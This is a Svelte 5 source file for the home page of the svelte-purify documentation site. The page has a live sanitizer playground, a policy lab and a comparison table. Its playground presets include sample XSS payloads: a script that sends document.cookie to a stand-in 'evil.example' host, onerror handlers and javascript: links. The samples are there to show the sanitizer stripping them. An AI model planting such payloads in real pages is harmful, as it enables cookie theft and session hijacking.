<script lang="ts">
    import { page } from '$app/state'
    import { FooterV2, getBreadcrumbContext, getSeoContext, HeaderV2 } from '@humanspeak/docs-kit'
    import { AnimatePresence, MotionButton, MotionSpan } from '@humanspeak/svelte-motion'
    import { SveltePurify, type Config } from '@humanspeak/svelte-purify'
    import '@fontsource-variable/inter/index.css'
    import '@fontsource-variable/jetbrains-mono/index.css'
    import favicon from '#lib/assets/logo.svg'
    import { docsConfig } from '#lib/docs-config.js'
    import { headerNav } from '#lib/docsNav.js'
    import { listExamples } from '#lib/examplesIndex.js'
    import githubStats from '#lib/github-stats.json'
    import { localStore } from '#lib/state/localStore.svelte.js'
    import posthog from 'posthog-js'
    import type { PageData } from './$types'

    const { data }: { data: PageData } = $props()
    const packageStats = $derived(data.packageStats)

    // ── Breadcrumb + SEO contexts ────────────────────────────────────
    const breadcrumbContext = getBreadcrumbContext()
    if (breadcrumbContext) breadcrumbContext.breadcrumbs = []

    const seo = getSeoContext()
    if (seo) {
        seo.title = 'Svelte Purify — DOMPurify HTML Sanitization for Svelte 5'
        seo.description =
            'Lightweight HTML sanitization component for Svelte 5 powered by DOMPurify — XSS defense, full Config passthrough, output truncation, snippet hooks, and SSR-safe edge rendering.'
        seo.ogTitle = 'Svelte Purify'
        seo.ogTagline =
            'Safe HTML rendering for Svelte 5 powered by DOMPurify — zero jsdom, edge-ready.'
        seo.ogFeatures = [
            'DOMPurify Engine',
            'Full Config API',
            'Svelte 5 Snippets',
            'SSR-Safe Edge'
        ]
        seo.ogSlug = 'home'
    }

    // ── Package + library stats ──────────────────────────────────────
    const dependencyCount = $derived(String(packageStats.dependencyCount ?? '—'))
    const PKG_NAME = $derived(packageStats.name)
    const PKG_VERSION = $derived(packageStats.version)
    const TARBALL_KIB = $derived(
        packageStats.tarballBytes !== null
            ? Math.round(packageStats.tarballBytes / 102.4) / 10
            : null
    )

    interface StatItem {
        k: string
        v: string
        sup?: string
        n: string
        ac?: boolean
    }

    const stats: StatItem[] = $derived([
        { k: 'engine', v: 'DOM', sup: 'Purify', n: 'cure53 sanitizer', ac: true },
        { k: 'props', v: '5', n: 'html · options · maxLength · snippets' },
        { k: 'edge ssr', v: '0', sup: 'jsdom', n: 'Workers · Pages · Node', ac: true },
        {
            k: 'tarball',
            v: TARBALL_KIB !== null ? String(TARBALL_KIB) : '—',
            sup: TARBALL_KIB !== null ? 'KiB' : undefined,
            n: 'packed (npm gz)'
        },
        { k: 'runtime deps', v: dependencyCount, n: 'direct npm dependencies' },
        { k: 'licence', v: 'MIT', n: `${githubStats.stars}★ on GitHub` }
    ])

    const features = [
        {
            title: 'Battle-Tested DOMPurify',
            body: 'Delegates parsing and filtering to cure53’s DOMPurify inside the browser’s real DOM parser — stripping scripts, inline on* handlers, javascript: URLs, and mXSS payloads.'
        },
        {
            title: 'Full Config Passthrough',
            body: 'Pass any DOMPurify Config object via options — ALLOWED_TAGS, ALLOWED_ATTR, FORBID_TAGS, ADD_TAGS, USE_PROFILES — with strict RETURN_DOM safety enforced.'
        },
        {
            title: 'Zero-jsdom Edge SSR',
            body: 'Never crashes on Cloudflare Workers, Pages, Vercel Edge, or Node SSR. Gates DOM sanitization cleanly on client mount with zero server DOM bloat.'
        },
        {
            title: 'Reactive Runes Updates',
            body: 'Built for Svelte 5 with $derived reactivity. Updating html, options, or maxLength immediately re-sanitizes without manual effects or {@html} boilerplate.'
        },
        {
            title: 'Output Truncation',
            body: 'Cap sanitized output length cleanly with maxLength — pair with ALLOWED_TAGS: [] to generate safe plain-text excerpts for cards and feeds.'
        },
        {
            title: 'Svelte 5 Snippet Hooks',
            body: 'Wrap sanitized markup with preHtml and postHtml {#snippet} blocks that receive the sanitized character count for counters, badges, and empty-state fallbacks.'
        }
    ]

    // ── FIG-002 · Live HTML Sanitizer Playground ─────────────────────
    const DEFAULT_PLAYGROUND_HTML = `<h3>Welcome to the HTML Playground</h3>
<p>Edit raw HTML live — safe tags like <strong>strong</strong>, <em>em</em>, <sup>sup</sup>, and <sub>sub</sub> survive sanitization.</p>
<p>Executable tags and inline handlers are stripped automatically:</p>
<script>alert('xss blocked')${'</scr' + 'ipt>'}
<img src="invalid" onerror="alert('xss blocked')" alt="" />
<iframe src="about:blank"></iframe>
<details open>
  <summary>Safe interactive disclosure</summary>
  <p>Native HTML elements like <code>&lt;details&gt;</code> render cleanly.</p>
</details>`

    const PRESET_PAYLOADS = [
        { label: 'default demo', html: DEFAULT_PLAYGROUND_HTML },
        {
            label: 'xss script + onerror',
            html: `<p>User comment with <strong>formatting</strong>:</p><script>fetch('https://evil.example/?c='+document.cookie)${'</scr' + 'ipt>'}<img src=x onerror="alert(1)" alt="blocked" /><a href="javascript:alert(1)">blocked link</a>`
        },
        {
            label: 'safe rich prose',
            html: `<h4>Release Summary</h4><p>Shipped <code>@humanspeak/svelte-purify</code> with full <em>DOMPurify</em> config passthrough and <a href="https://purify.svelte.page/docs">Svelte 5 docs</a>.</p>`
        }
    ]

    let urlText = page.url.searchParams.get('html')
    if (urlText) {
        try {
            urlText = decodeURIComponent(urlText)
        } catch {
            urlText = null
        }
    }

    const storedHtml = localStore<string>('html', DEFAULT_PLAYGROUND_HTML, urlText)
    let playgroundHtml = $state(storedHtml.value)

    $effect(() => {
        storedHtml.value = playgroundHtml
    })

    const applyPreset = (html: string) => {
        playgroundHtml = html
    }

    // ── FIG-004 · DOMPurify Policy Lab ───────────────────────────────
    const LAB_SOURCE = `<h4>CMS Announcement</h4>
<p>Updated <strong>sanitization policy</strong> with <em>DOMPurify</em>, <code>Config</code> types, and <a href="https://svelte.page">external links</a>.</p>
<p style="color:#3dbba0">Styled inline note for rich editors.</p>`

    interface LabPolicy {
        id: string
        label: string
        options: Config | undefined
    }

    const labPolicies: LabPolicy[] = [
        { id: 'default', label: 'default', options: undefined },
        {
            id: 'inline',
            label: 'inline-only',
            options: { ALLOWED_TAGS: ['p', 'strong', 'em', 'code'], ALLOWED_ATTR: [] }
        },
        { id: 'text', label: 'plain-text', options: { ALLOWED_TAGS: [] } },
        {
            id: 'forbid',
            label: 'forbid-strong',
            options: { FORBID_TAGS: ['strong', 'h4'], FORBID_ATTR: ['style'] }
        }
    ]

    let activePolicyId = $state('default')
    let labMaxLength = $state(240)
    const activePolicy = $derived(
        labPolicies.find((p) => p.id === activePolicyId) ?? labPolicies[0]
    )

    // ── FIG-005 · Comparison Matrix ──────────────────────────────────
    type Cell = boolean | string
    interface CompareRow {
        slug: string | null
        name: string
        runtime: string
        xssSafe: Cell
        svelte5: Cell
        edgeSsr: Cell
        configApi: Cell
        snippets: Cell
    }

    const compareRows: CompareRow[] = [
        {
            slug: null,
            name: '@humanspeak/svelte-purify',
            runtime: 'Svelte 5',
            xssSafe: true,
            svelte5: true,
            edgeSsr: true,
            configApi: true,
            snippets: true
        },
        {
            slug: 'vs-dompurify',
            name: 'dompurify (raw)',
            runtime: 'browser JS',
            xssSafe: true,
            svelte5: false,
            edgeSsr: 'manual guard',
            configApi: true,
            snippets: false
        },
        {
            slug: 'vs-isomorphic-dompurify',
            name: 'isomorphic-dompurify',
            runtime: 'Node + jsdom',
            xssSafe: true,
            svelte5: false,
            edgeSsr: false,
            configApi: true,
            snippets: false
        },
        {
            slug: 'vs-sanitize-html',
            name: 'sanitize-html',
            runtime: 'JS parser',
            xssSafe: 'allowlist',
            svelte5: false,
            edgeSsr: true,
            configApi: 'custom',
            snippets: false
        },
        {
            slug: 'vs-raw-html',
            name: 'raw {@html}',
            runtime: 'Svelte built-in',
            xssSafe: false,
            svelte5: true,
            edgeSsr: true,
            configApi: false,
            snippets: false
        }
    ]

    const formatCell = (val: Cell): { text: string; cls: string } => {
        if (val === true) return { text: 'yes', cls: 'y' }
        if (val === false) return { text: 'no', cls: 'n' }
        return { text: val, cls: '' }
    }

    const featuredExamples = listExamples()

    // ── Copy install + PostHog analytics ─────────────────────────────
    let copied = $state(false)
    let copyTimer: ReturnType<typeof setTimeout> | undefined

    const captureGetStarted = () => posthog.capture('get_started_clicked', { location: 'hero' })
    const captureExampleTile = (slug: string, title: string, index: number) =>
        posthog.capture('example_tile_clicked', { slug, title, index })
    const captureCompareLibrary = (library: string, libraryName: string) =>
        posthog.capture('compare_library_clicked', { library, ['library_name']: libraryName })
    const captureAILink = (type: string, path: string) =>
        posthog.capture('llms_txt_opened', { type, path })

    const copyInstall = () => {
        if (typeof navigator !== 'undefined' && navigator.clipboard) {
            navigator.clipboard.writeText(`npm i ${PKG_NAME}`).catch(() => {})
        }
        posthog.capture('install_command_copied', { package: PKG_NAME, version: PKG_VERSION })
        copied = true
        if (copyTimer) clearTimeout(copyTimer)
        copyTimer = setTimeout(() => {
            copied = false
        }, 1800)
    }
</script>

<div class="brut-wrap" id="top">
    <HeaderV2 config={docsConfig} {favicon} version={PKG_VERSION} nav={headerNav} />

    <main class="brut">
        <!-- ── Coordinate strip ─────────────────────────────────────── -->
        <div class="brut-coord" aria-hidden="true">
            {#each Array.from({ length: 12 }, (_, i) => i) as i (i)}
                <div>{String(i + 1).padStart(2, '0')}</div>
            {/each}
        </div>

        <!-- ── FIG-001 · MASTHEAD ───────────────────────────────────── -->
        <section class="brut-hero">
            <div class="corner tr">FIG-001 · MASTHEAD</div>
            <aside class="meta">
                <div><span class="k">package</span> · <span class="v">{PKG_NAME}</span></div>
                <div><span class="k">version</span> · <span class="v">{PKG_VERSION}</span></div>
                <div><span class="k">target</span> · <span class="v">svelte 5</span></div>
                <hr />
                <div>
                    <span class="k">tarball</span> ·
                    <span class="v">{TARBALL_KIB !== null ? `${TARBALL_KIB} KiB gz` : '—'}</span>
                </div>
                <div><span class="k">deps</span> · <span class="v">{dependencyCount}</span></div>
                <div><span class="k">licence</span> · <span class="v">MIT</span></div>
                <hr />
                <div><span class="k">engine</span> · <span class="v accent">DOMPurify</span></div>
                <div><span class="k">jsdom</span> · <span class="v">none (edge-safe)</span></div>
                <div><span class="k">props</span> · <span class="v">5</span></div>
                <hr />
                <div class="k">// scroll for full spec</div>
            </aside>
            <div class="hero-body">
                <h1>
                    <span class="mark" aria-hidden="true">
                        <span>svelte</span><span class="slash">/</span><span>purify</span><span
                            class="end"
                        >
                            .
                        </span>
                    </span>
                    <span class="sr-only">
                        Svelte Purify — DOMPurify HTML sanitization component for Svelte 5
                    </span>
                </h1>
                <p class="sub">
                    <b>Safe HTML rendering for Svelte 5.</b> A lightweight
                    <code>&lt;SveltePurify&gt;</code> component backed by <b>DOMPurify</b> — strips
                    <code>&lt;script&gt;</code> tags, inline event handlers, and
                    <code>javascript:</code> URLs with full <code>Config</code> passthrough,
                    <code>maxLength</code> truncation, Svelte 5 snippet hooks, and zero-<code>
                        jsdom
                    </code>
                    SSR safety for Cloudflare Workers and edge runtimes.
                </p>
                <div class="cta-row">
                    <a class="pri" href="/docs" onclick={captureGetStarted}>get started ↗</a>
                    <a href="/docs/api-reference">api reference</a>
                    <a href="/examples">live sanitizer examples</a>
                    <MotionButton
                        class="inst"
                        type="button"
                        onclick={copyInstall}
                        aria-label="Copy install command"
                        whileTap={{ scale: 0.97 }}
                        whileHover={{ scale: 1.01 }}
                        transition={{ type: 'spring', stiffness: 360, damping: 26 }}
                    >
                        <span class="inst-prompt">$</span>
                        <span class="inst-cmd">npm i <span class="pkg">{PKG_NAME}</span></span>
                        <span class="inst-copy {copied ? 'is-copied' : ''}">
                            <AnimatePresence initial={false}>
                                <MotionSpan
                                    key={copied ? 'copied' : 'idle'}
                                    class="inst-copy-label"
                                    initial={{ opacity: 0, y: 6 }}
                                    animate={{ opacity: 1, y: 0 }}
                                    exit={{ opacity: 0, y: -6 }}
                                    transition={{ duration: 0.18, ease: 'easeOut' }}
                                >
                                    {copied ? '✓ copied' : 'copy'}
                                </MotionSpan>
                            </AnimatePresence>
                        </span>
                    </MotionButton>
                </div>
            </div>
            <div class="corner bl">FIG-001</div>
            <div class="corner br">SHEET 01 / 06</div>
        </section>

        <!-- ── Stats row ───────────────────────────────────────────── -->
        <section class="brut-stats">
            {#each stats as s, i (s.k)}
                <div class="s {s.ac ? 'ac' : ''}" data-idx="/0{i + 1}">
                    <div class="k">{s.k}</div>
                    <div class="v">
                        <span class="v-num">{s.v}</span>{#if s.sup}<span class="v-unit">
                                {s.sup}
                            </span>{/if}
                    </div>
                    <div class="note">{s.n}</div>
                </div>
            {/each}
        </section>

        <!-- ── FIG-002 · LIVE PLAYGROUND ───────────────────────────── -->
        <section class="brut-demo" id="playground">
            <div class="lede">
                <div class="k">FIG-002 / PLAYGROUND</div>
                <h2>sanitize html <span>live</span>.</h2>
                <p>
                    Edit raw HTML on the left or inject an XSS preset. Every change flows through
                    <code>&lt;SveltePurify&gt;</code> and DOMPurify in real time.
                </p>
            </div>
            <div class="panel">
                <div class="bar">
                    <span>
                        <span class="lbl">file</span> ·
                        <span class="v">playground.svelte</span>
                    </span>
                    <span>
                        <span class="lbl">raw</span>
                        <span class="v">{playgroundHtml.length} chars</span>
                    </span>
                    <span class="live">● DOMPURIFY ACTIVE</span>
                    {#each PRESET_PAYLOADS as preset (preset.label)}
                        <button class="ctrl" type="button" onclick={() => applyPreset(preset.html)}>
                            {preset.label}
                        </button>
                    {/each}
                </div>
                <div class="play-split">
                    <div class="play-col">
                        <div class="play-col-head">raw html input</div>
                        <textarea
                            bind:value={playgroundHtml}
                            aria-label="Raw HTML playground input"
                            class="play-textarea"
                            rows={11}></textarea>
                    </div>
                    <div class="play-col">
                        <div class="play-col-head">sanitized render</div>
                        <div
                            class="play-preview prose-v2 prose prose-sm dark:prose-invert max-w-none"
                        >
                            <SveltePurify html={playgroundHtml}>
                                {#snippet postHtml(len)}
                                    <div class="lab-meta">
                                        sanitized output: {len} chars · stripped
                                        {Math.max(0, playgroundHtml.length - len)} chars
                                    </div>
                                {/snippet}
                            </SveltePurify>
                        </div>
                    </div>
                </div>
                <div class="footer">
                    <div>engine · <span class="v">DOMPurify</span></div>
                    <div>policy · <span class="v accent">default safe allowlist</span></div>
                    <div>url sync · <span class="v">?html=</span></div>
                    <div>
                        full demo ·
                        <a class="foot-link" href="/examples/playground">/examples/playground ↗</a>
                    </div>
                </div>
            </div>
        </section>

        <!-- ── FIG-003 · CAPABILITIES ──────────────────────────────── -->
        <section class="brut-feat">
            <div class="lede">
                <div class="k">FIG-003 / CAPABILITIES</div>
                <h2>why <span>svelte purify</span>.</h2>
                <p>
                    Safe HTML rendering for Svelte 5 — full DOMPurify power without SSR crashes or
                    jsdom bloat.
                </p>
            </div>
            <div class="grid">
                {#each features as f, i (f.title)}
                    <div class="cell">
                        <div class="id">
                            № {String(i + 1).padStart(2, '0')} / {String(features.length).padStart(
                                2,
                                '0'
                            )}
                        </div>
                        <div class="corner">▢</div>
                        <h3>{f.title}</h3>
                        <p>{f.body}</p>
                        <div class="marker"></div>
                    </div>
                {/each}
            </div>
        </section>

        <!-- ── FIG-004 · POLICY LAB ────────────────────────────────── -->
        <section class="brut-lab" id="policy-lab">
            <div class="lede">
                <div class="k">FIG-004 / POLICY LAB</div>
                <h2>tune <span>dompurify</span> policies live.</h2>
                <p>
                    Switch allowlists, forbid tags, or drag <code>maxLength</code> to see how
                    <code>options</code> transforms the rendered markup.
                </p>
            </div>
            <div class="panel">
                <div class="head">
                    <span class="head-k">policy ·</span>
                    {#each labPolicies as pol (pol.id)}
                        <button
                            type="button"
                            class="tab {activePolicyId === pol.id ? 'on' : ''}"
                            onclick={() => (activePolicyId = pol.id)}
                        >
                            {pol.label}
                        </button>
                    {/each}
                    <span class="grow"></span>
                    <label class="strip-lbl">
                        <span class="strip-k">maxLength</span>
                        <input
                            type="range"
                            min="40"
                            max="240"
                            step="10"
                            bind:value={labMaxLength}
                            aria-label="Maximum output length"
                        />
                        <span class="strip-v">{labMaxLength}</span>
                    </label>
                </div>
                <div class="lab-split">
                    <div class="lab-col">
                        <div class="play-col-head">DOMPurify Config</div>
                        <pre class="lab-code">{activePolicy.options
                                ? JSON.stringify(activePolicy.options, null, 2)
                                : '// undefined (DOMPurify defaults)'}</pre>
                    </div>
                    <div class="lab-col">
                        <div class="play-col-head">Rendered Output</div>
                        <div
                            class="play-preview prose-v2 prose prose-sm dark:prose-invert max-w-none"
                        >
                            <SveltePurify
                                html={LAB_SOURCE}
                                options={activePolicy.options}
                                maxLength={labMaxLength}
                            >
                                {#snippet postHtml(fullLen)}
                                    <div class="lab-meta">
                                        {fullLen > labMaxLength
                                            ? `truncated ${labMaxLength} / ${fullLen} chars`
                                            : `${fullLen} sanitized chars`}
                                    </div>
                                {/snippet}
                            </SveltePurify>
                        </div>
                    </div>
                </div>
            </div>
        </section>

        <!-- ── FIG-005 · COMPARISON MATRIX ─────────────────────────── -->
        <section class="brut-comp" id="compare">
            <div class="k">FIG-005 / COMPARE</div>
            <h2>how we <span>compare</span>.</h2>
            <p class="lede-p">
                Honest, side-by-side comparison with every HTML sanitization approach you’d consider
                for Svelte 5 and SvelteKit.
            </p>
            <div class="comp-scroll">
                <table>
                    <thead>
                        <tr>
                            <th>library</th>
                            <th>runtime</th>
                            <th>xss safe</th>
                            <th>svelte 5</th>
                            <th>edge ssr</th>
                            <th>config api</th>
                            <th>snippets</th>
                        </tr>
                    </thead>
                    <tbody>
                        {#each compareRows as row, i (row.name)}
                            {@const xss = formatCell(row.xssSafe)}
                            {@const s5 = formatCell(row.svelte5)}
                            {@const edge = formatCell(row.edgeSsr)}
                            {@const cfg = formatCell(row.configApi)}
                            {@const snip = formatCell(row.snippets)}
                            <tr class={i === 0 ? 'us-row' : ''}>
                                <td class={i === 0 ? 'us' : ''}>
                                    {#if row.slug}
                                        <a
                                            class="comp-link"
                                            href="/compare/{row.slug}"
                                            onclick={() =>
                                                captureCompareLibrary(row.slug!, row.name)}
                                        >
                                            {row.name}
                                        </a>
                                    {:else}
                                        {row.name}
                                    {/if}{i === 0 ? ' ●' : ''}
                                </td>
                                <td class={i === 0 ? 'us' : ''}>{row.runtime}</td>
                                <td class={xss.cls}>{xss.text}</td>
                                <td class={s5.cls}>{s5.text}</td>
                                <td class={edge.cls}>{edge.text}</td>
                                <td class={cfg.cls}>{cfg.text}</td>
                                <td class={snip.cls}>{snip.text}</td>
                            </tr>
                        {/each}
                    </tbody>
                </table>
            </div>
        </section>

        <!-- ── FIG-006 · AI-READY DOCS ─────────────────────────────── -->
        <section class="brut-ai" id="ai-ready">
            <div class="lede">
                <div class="k">FIG-006 / AI-READY</div>
                <h2>built for <span>ai-assisted</span> code.</h2>
                <p>
                    Point Cursor, Claude Code, or any LLM at the manifests below and they know the
                    exact Svelte Purify props, DOMPurify Config options, and edge SSR semantics.
                </p>
            </div>
            <div class="ai-panel">
                <div class="ai-head">
                    <span class="ai-tab on">llms.txt</span>
                    <span class="ai-tab">llms-full.txt</span>
                    <span class="grow"></span>
                    <span class="ai-meta">/llmstxt.org</span>
                </div>
                <div class="ai-grid">
                    <a
                        class="ai-cell"
                        href="/llms.txt"
                        target="_blank"
                        rel="noopener"
                        onclick={() => captureAILink('index', '/llms.txt')}
                    >
                        <div class="ai-cell-k">01 · index</div>
                        <h3>
                            <code>/llms.txt</code>
                        </h3>
                        <p>
                            Compact map. Install command, props, Config types, doc URLs, and
                            comparison summaries for fast agent lookup.
                        </p>
                        <div class="ai-cell-foot">index · open ↗</div>
                    </a>
                    <a
                        class="ai-cell"
                        href="/llms-full.txt"
                        target="_blank"
                        rel="noopener"
                        onclick={() => captureAILink('full', '/llms-full.txt')}
                    >
                        <div class="ai-cell-k">02 · full</div>
                        <h3>
                            <code>/llms-full.txt</code>
                        </h3>
                        <p>
                            Complete reference dump — every guide, DOMPurify policy recipe, snippet
                            hook pattern, and SSR caveat in one file.
                        </p>
                        <div class="ai-cell-foot">full docs · open ↗</div>
                    </a>
                    <a
                        class="ai-cell"
                        href="/docs"
                        onclick={() => captureAILink('per-page', '/docs')}
                    >
                        <div class="ai-cell-k">03 · per-page mirrors</div>
                        <h3>
                            <code>/docs/&lt;slug&gt;.md</code>
                        </h3>
                        <p>
                            Every doc page mirrored as raw markdown. Append <code>.md</code> to any doc
                            URL to fetch clean source an agent can quote verbatim.
                        </p>
                        <div class="ai-cell-foot">Open Markdown mirror ↗</div>
                    </a>
                </div>
                <div class="ai-prompt">
                    <span class="ai-prompt-k">// example prompt</span>
                    <code>
                        Use https://purify.svelte.page/llms.txt as the source for Svelte Purify
                        APIs. Replace unsafe <em>&#123;@html&#125;</em> calls in this Svelte 5 app
                        with
                        <em>&lt;SveltePurify&gt;</em> using an explicit ALLOWED_TAGS policy.
                    </code>
                </div>
            </div>
        </section>

        <!-- ── FIG-007 · EXAMPLES ──────────────────────────────────── -->
        <section class="brut-ex">
            <div class="lede">
                <div class="k">FIG-007 / EXAMPLES</div>
                <h2>explore <span>interactive examples</span>.</h2>
                <p>
                    Live playground, XSS payload stripping, DOMPurify policies, truncation, and
                    Svelte 5 snippet hooks — every concept has a copy-pasteable demo.
                </p>
            </div>
            <div>
                <div class="grid">
                    {#each featuredExamples as ex, i (ex.slug)}
                        <a
                            class="cell"
                            href={ex.route}
                            onclick={() => captureExampleTile(ex.slug, ex.title, i)}
                        >
                            <div class="id">
                                № {String(i + 1).padStart(2, '0')} / {String(
                                    featuredExamples.length
                                ).padStart(2, '0')}
                            </div>
                            <div class="corner">↗</div>
                            <h3>{ex.title}</h3>
                            <p>{ex.description}</p>
                            <div class="marker"></div>
                        </a>
                    {/each}
                </div>
                <a class="ex-all" href="/examples">view all sanitizer examples →</a>
            </div>
        </section>

        <!-- ── Big-type footer ─────────────────────────────────────── -->
        <section class="brut-foot">
            <div class="info">
                <div>SET / JETBRAINS MONO + INTER</div>
                <div>HUMANSPEAK · 2026</div>
                <div>MIT LICENCE</div>
                <div class="v">● {PKG_VERSION}</div>
            </div>
            <MotionButton
                class="big"
                type="button"
                onclick={copyInstall}
                aria-label="Copy install command"
                whileTap={{ scale: 0.985 }}
                whileHover={{ scale: 1.005 }}
                transition={{ type: 'spring', stiffness: 280, damping: 22 }}
            >
                npm&nbsp;i&nbsp;<span>@humanspeak/</span><br />svelte-purify
                <span class="copy-hint">
                    <AnimatePresence initial={false}>
                        <MotionSpan
                            key={copied ? 'copied' : 'idle'}
                            class="copy-hint-label"
                            initial={{ opacity: 0, y: 8 }}
                            animate={{ opacity: 1, y: 0 }}
                            exit={{ opacity: 0, y: -8 }}
                            transition={{ duration: 0.22, ease: 'easeOut' }}
                        >
                            {copied ? '✓ copied to clipboard' : 'click to copy'}
                        </MotionSpan>
                    </AnimatePresence>
                </span>
            </MotionButton>
            <div class="info right">
                <div>SHEET 06 / 06</div>
                <div>END OF DOCUMENT</div>
                <a class="v" href="#top">↩ TO TOP</a>
            </div>
        </section>
    </main>

    <FooterV2 version={PKG_VERSION} />
</div>

<style>
    .brut-coord {
        display: grid;
        grid-template-columns: repeat(12, 1fr);
        border-bottom: 1px solid var(--brut-rule);
        font-size: 10px;
        color: var(--brut-ink-3);
        letter-spacing: 0.14em;
    }
    .brut-coord div {
        padding: 6px 8px;
        border-right: 1px solid var(--brut-rule);
    }
    .brut-coord div:last-child {
        border-right: 0;
    }

    /* ── Hero ─────────────────────────────────────────────────────── */
    .brut-hero {
        padding: 80px 24px 32px;
        display: grid;
        grid-template-columns: 220px 1fr;
        gap: 24px;
        border-bottom: 1px solid var(--brut-rule);
        position: relative;
    }
    .brut-hero .meta {
        display: flex;
        flex-direction: column;
        gap: 8px;
        font-size: 11px;
        color: var(--brut-ink-3);
        margin: 0;
    }
    .brut-hero .meta .k {
        color: var(--brut-ink-3);
    }
    .brut-hero .meta .v {
        color: var(--brut-ink);
    }
    .brut-hero .meta .v.accent {
        color: var(--brut-accent);
    }
    .brut-hero .meta hr {
        border: 0;
        border-top: 1px dashed var(--brut-rule);
        margin: 8px 0;
    }
    .brut-hero h1 {
        margin: 0;
        font-family: 'JetBrains Mono Variable', 'JetBrains Mono', ui-monospace, monospace;
        font-size: clamp(56px, 11vw, 152px);
        line-height: 0.88;
        font-weight: 500;
        letter-spacing: -0.06em;
        text-transform: lowercase;
    }
    .brut-hero h1 .slash {
        color: var(--brut-accent);
    }
    .brut-hero h1 .end {
        color: var(--brut-ink-3);
    }
    .brut-hero .sub {
        margin: 28px 0 0;
        max-width: 720px;
        font-size: 17px;
        line-height: 1.5;
        color: var(--brut-ink-2);
        font-family: 'Inter Variable', 'Inter', system-ui, sans-serif;
        letter-spacing: -0.01em;
    }
    .brut-hero .sub b {
        color: var(--brut-ink);
        font-weight: 600;
    }
    .brut-hero .sub code {
        font-family: 'JetBrains Mono Variable', 'JetBrains Mono', ui-monospace, monospace;
        background: var(--brut-bg-2);
        border: 1px solid var(--brut-rule);
        padding: 0 5px;
        font-size: 14.5px;
        color: var(--brut-ink);
    }
    .brut-hero .cta-row {
        margin-top: 28px;
        display: flex;
        flex-wrap: wrap;
        gap: 0;
        align-items: stretch;
        width: fit-content;
        max-width: 100%;
    }
    .brut-hero .cta-row > * {
        padding: 10px 14px;
        border: 1px solid var(--brut-rule);
        background: var(--brut-bg);
        display: inline-flex;
        align-items: center;
        gap: 8px;
        font-size: 13px;
        color: var(--brut-ink);
        cursor: pointer;
        font-family: inherit;
        text-decoration: none;
        position: relative;
        z-index: 1;
        transition:
            background 0.15s,
            border-color 0.15s;
    }
    .brut-hero .cta-row > * + * {
        margin-left: -1px;
    }
    .brut-hero .cta-row > *:hover {
        z-index: 2;
    }
    .brut-hero .cta-row .pri {
        background: var(--brut-accent);
        color: var(--brut-accent-ink);
        font-weight: 600;
        border-color: var(--brut-accent);
    }
    .brut-hero .cta-row .pri:hover {
        background: var(--brut-accent-hover);
        border-color: var(--brut-accent-hover);
    }
    .brut-hero .cta-row a:not(.pri):hover,
    .brut-hero .cta-row :global(.inst:hover) {
        background: var(--brut-bg-2);
        border-color: var(--brut-rule-2);
    }
    .brut-hero .cta-row :global(.inst) {
        padding: 10px 18px;
        border: 1px solid var(--brut-rule);
        background: var(--brut-bg-2);
        color: var(--brut-ink-2);
        font-family: inherit;
        font-size: 13px;
        display: inline-flex;
        align-items: center;
        gap: 10px;
        cursor: pointer;
        position: relative;
        z-index: 1;
        margin-left: -1px;
        transition:
            background 0.15s,
            border-color 0.15s;
    }
    .brut-hero .cta-row :global(.inst .inst-prompt) {
        color: var(--brut-ink-3);
    }
    .brut-hero .cta-row :global(.inst .inst-cmd) {
        color: var(--brut-ink-2);
    }
    .brut-hero .cta-row :global(.inst .inst-cmd .pkg) {
        color: var(--brut-ink);
    }
    .brut-hero .cta-row :global(.inst .inst-copy) {
        margin-left: 4px;
        padding: 2px 8px;
        font-size: 10.5px;
        letter-spacing: 0.14em;
        text-transform: uppercase;
        color: var(--brut-accent);
        border: 1px solid var(--brut-rule);
        display: inline-grid;
        align-items: center;
        justify-items: center;
        min-width: 84px;
        height: 20px;
        overflow: hidden;
        transition:
            border-color 0.2s,
            background 0.2s;
    }
    .brut-hero .cta-row :global(.inst .inst-copy.is-copied) {
        border-color: var(--brut-accent);
        background: var(--brut-accent-soft);
    }
    .brut-hero .cta-row :global(.inst .inst-copy-label) {
        grid-area: 1 / 1;
        display: inline-block;
        white-space: nowrap;
        will-change: transform, opacity;
    }
    .brut-hero .corner {
        position: absolute;
        font-size: 10px;
        color: var(--brut-ink-3);
        letter-spacing: 0.14em;
    }
    .brut-hero .corner.tr {
        top: 12px;
        right: 24px;
    }
    .brut-hero .corner.bl {
        bottom: 12px;
        left: 24px;
    }
    .brut-hero .corner.br {
        bottom: 12px;
        right: 24px;
    }

    /* ── Stats row ────────────────────────────────────────────────── */
    .brut-stats {
        display: grid;
        grid-template-columns: repeat(6, 1fr);
        border-bottom: 1px solid var(--brut-rule);
    }
    .brut-stats .s {
        padding: 28px 24px;
        border-right: 1px solid var(--brut-rule);
        position: relative;
        min-height: 160px;
        display: flex;
        flex-direction: column;
        justify-content: space-between;
    }
    .brut-stats .s:last-child {
        border-right: 0;
    }
    .brut-stats .s .k {
        font-size: 10.5px;
        letter-spacing: 0.14em;
        color: var(--brut-ink-3);
    }
    .brut-stats .s .v {
        font-size: 52px;
        line-height: 1;
        font-weight: 500;
        letter-spacing: -0.04em;
        display: inline-flex;
        align-items: baseline;
        gap: 4px;
        white-space: nowrap;
    }
    .brut-stats .s .v-unit {
        font-size: 20px;
        letter-spacing: 0;
        font-weight: 500;
        color: inherit;
        line-height: 1;
    }
    .brut-stats .s .note {
        font-size: 11px;
        color: var(--brut-ink-2);
    }
    .brut-stats .s.ac .v {
        color: var(--brut-accent);
    }
    .brut-stats .s::after {
        content: attr(data-idx);
        position: absolute;
        top: 12px;
        right: 14px;
        font-size: 10px;
        color: var(--brut-ink-3);
    }

    /* ── Shared ledes ─────────────────────────────────────────────── */
    .brut-demo .lede,
    .brut-feat .lede,
    .brut-lab .lede,
    .brut-ai .lede {
        font-size: 10.5px;
        color: var(--brut-ink-3);
        letter-spacing: 0.14em;
    }
    .brut-demo .lede h2,
    .brut-feat .lede h2,
    .brut-lab .lede h2,
    .brut-ai .lede h2 {
        font-family: 'JetBrains Mono Variable', 'JetBrains Mono', ui-monospace, monospace;
        font-size: 28px;
        color: var(--brut-ink);
        margin: 12px 0 0;
        letter-spacing: -0.02em;
        text-transform: lowercase;
        font-weight: 500;
    }
    .brut-demo .lede h2 span,
    .brut-feat .lede h2 span,
    .brut-lab .lede h2 span,
    .brut-ai .lede h2 span {
        color: var(--brut-accent);
    }
    .brut-demo .lede p,
    .brut-feat .lede p,
    .brut-lab .lede p,
    .brut-ai .lede p {
        font-family: 'Inter Variable', 'Inter', system-ui, sans-serif;
        color: var(--brut-ink-2);
        margin: 12px 0 0;
        font-size: 13px;
        line-height: 1.55;
        letter-spacing: 0;
    }

